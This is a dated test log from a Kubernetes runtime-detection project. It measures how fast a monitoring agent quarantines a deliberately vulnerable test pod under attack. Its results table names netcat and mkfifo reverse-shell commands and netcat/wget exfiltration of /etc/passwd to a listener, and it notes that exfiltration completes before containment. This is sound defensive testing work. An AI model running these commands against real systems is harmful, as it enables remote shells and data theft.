# 2026-12-13: detection fixes on the dev cluster

Agent `v0.5.2-dev` (commit `540edc3`) on `akmal-vm-node2`, mode `enforcement`.
The live risk policy received the same `network_tool: 85` and `SUSPICIOUS: 100`
changes as `config/risk_scoring_policy.yaml`, and both TracingPolicies from
`deploy/tetragon-tracing-policy.yaml` were applied. The Cilium policy is the
one from `main` (no probe fix, no freeze), so these runs measure detection,
not how quickly the attacker is cut off.

Target: `ztre-test/vulnerable-web` (asset score 25) through the deliberate RCE
endpoint `/exec` on NodePort 30080. Listener: bastion `10.91.128.10:4444`.
One run per case.

| Case | v0.5.1-dev (2026-12-12) | v0.5.2-dev quarantined after | Highest payload score | Bytes at listener |
|---|---|---|---|---|
| `nc IP 4444 -e /bin/sh` | contained (70) | 105 ms | 85 (`reverse_shell`) | 1300, interactive for 20 s |
| `nc IP 4444 < /etc/passwd` | **not contained** (45/55) | 89 ms | 77.5 (`network_tool`) | 702 |
| `wget --post-file=/etc/passwd` | contained (75) | 109 ms | 75 | 866 |
| mkfifo + `/bin/ash -i` + `nc` | contained via `sh -> sh` | 82 ms | 77.5 (`ash` 70, `nc` 77.5) | 1395, interactive for 20 s |
| `echo ... >> /etc/hosts` | not reported (busybox uses `open`) | 87 ms | 65 (`file_write_etc` via `sys_open`) | 0 |

In every case the first event, `vulnerable-web -> sh -c ...`, already scored
70 (unknown parent is now context 100), so the pod was quarantined before the
payload event was scored. The payload scores show what each rule contributes
on its own.

False positives:

- Five replacement pods started during the runs. None was quarantined; each
  produced one `containerd-shim-runc-v2 -> vulnerable-web` alert at 45.
- `kubectl exec ... sh -c "which ...; ls"` into the pod: 4 alerts at 45, no
  quarantine.
- After the runs, 3 minutes idle: 0 alerts. Before the fix the idle pod
  produced one alert every 3 s from the `sys_close` hook.
- TracingPolicy check (namespaced copies in `ztre-cmp`): reads of
  `/etc/hostname`, `/etc/passwd`, `/etc/localtime` and `/etc/ld.so.cache` are
  not reported; writes through `openat` (glibc, flags 577 and 2369) and
  `open` (busybox, flags 33345 and 33857) are.

Still open:

- Exfiltration completes before quarantine (702 and 866 bytes arrived). The
  response follows the exec, so a one-shot command is not prevented.
- Without the Tetragon freeze (`feat/two-phase-containment`) the reverse
  shells stayed interactive for the full 20 s window. Quarantined pods also
  went `0/1 Ready`, the kubelet probe issue fixed on that branch.
- Interpreter reverse shells are covered by unit tests only; the test image
  has no python or perl.
- One run per case.
